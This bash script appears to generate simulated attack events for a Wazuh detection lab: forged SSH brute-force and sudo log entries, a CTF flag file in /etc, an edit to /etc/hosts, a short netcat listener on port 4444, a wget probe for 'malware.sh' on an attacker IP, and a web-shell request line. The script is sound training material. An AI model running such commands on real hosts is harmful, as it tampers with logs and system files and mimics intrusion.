#!/bin/bash
# Simulates attack scenarios so the Wazuh lab has interesting events to investigate.

echo "[sim] Starting attack simulation..."

# ── 1. Simulate SSH brute-force attempts in auth.log ─────────────────────
# Wazuh monitors /var/log/auth.log by default on Ubuntu
echo "[sim] Generating SSH brute-force log entries..."
for i in $(seq 1 15); do
    PORT=$((50000 + i))
    echo "$(date '+%b %d %H:%M:%S') ubuntu-agent sshd[1337]: Failed password for invalid user admin from 10.10.10.100 port ${PORT} ssh2" \
        >> /var/log/auth.log
    sleep 0.5
done

# A successful login after brute force (escalation pattern)
echo "$(date '+%b %d %H:%M:%S') ubuntu-agent sshd[1337]: Accepted password for root from 10.10.10.100 port 55000 ssh2" \
    >> /var/log/auth.log
sleep 1

# ── 2. Simulate sudo / privilege escalation ───────────────────────────────
echo "[sim] Generating privilege escalation log entries..."
echo "$(date '+%b %d %H:%M:%S') ubuntu-agent sudo:  labuser : TTY=pts/0 ; PWD=/home/labuser ; USER=root ; COMMAND=/bin/bash" \
    >> /var/log/auth.log
echo "$(date '+%b %d %H:%M:%S') ubuntu-agent sudo:  labuser : TTY=pts/0 ; PWD=/home/labuser ; USER=root ; COMMAND=/usr/bin/passwd root" \
    >> /var/log/auth.log
sleep 1

# ── 3. FIM — create a suspicious file in /etc ─────────────────────────────
echo "[sim] Creating FIM trigger files..."
cat > /etc/ctf_flag.txt << 'EOF'
# CTF Flag - Wazuh FIM Detection
# This file was created by the attacker simulation.
FLAG{wazuh_fim_detects_everything}
EOF

# Modify /etc/hosts to trigger another FIM alert
echo "# Modified by attacker simulation" >> /etc/hosts
sleep 2

# ── 4. Suspicious process execution ──────────────────────────────────────
echo "[sim] Executing suspicious processes (netcat, wget)..."
timeout 3 nc -lvp 4444 2>/dev/null &
sleep 2
kill %1 2>/dev/null || true

# Simulate a download attempt
wget -q --spider http://10.10.10.100/malware.sh 2>/dev/null || true

# ── 5. Write suspicious entries to syslog ────────────────────────────────
echo "[sim] Writing suspicious syslog entries..."
logger -t "SUSPICIOUS" "Unexpected crontab modification by labuser"
logger -t "SUSPICIOUS" "Outbound connection to 10.10.10.100:4444 (C2 candidate)"
sleep 1

# ── 6. Simulate a web shell access pattern ───────────────────────────────
echo "[sim] Writing Apache-style web shell log..."
mkdir -p /var/log/apache2
echo '10.10.10.100 - - ['"$(date '+%d/%b/%Y:%H:%M:%S %z')"'] "GET /uploads/shell.php?cmd=id HTTP/1.1" 200 42' \
    >> /var/log/apache2/access.log

echo "[sim] Attack simulation complete. Events should appear in Wazuh within 30s."
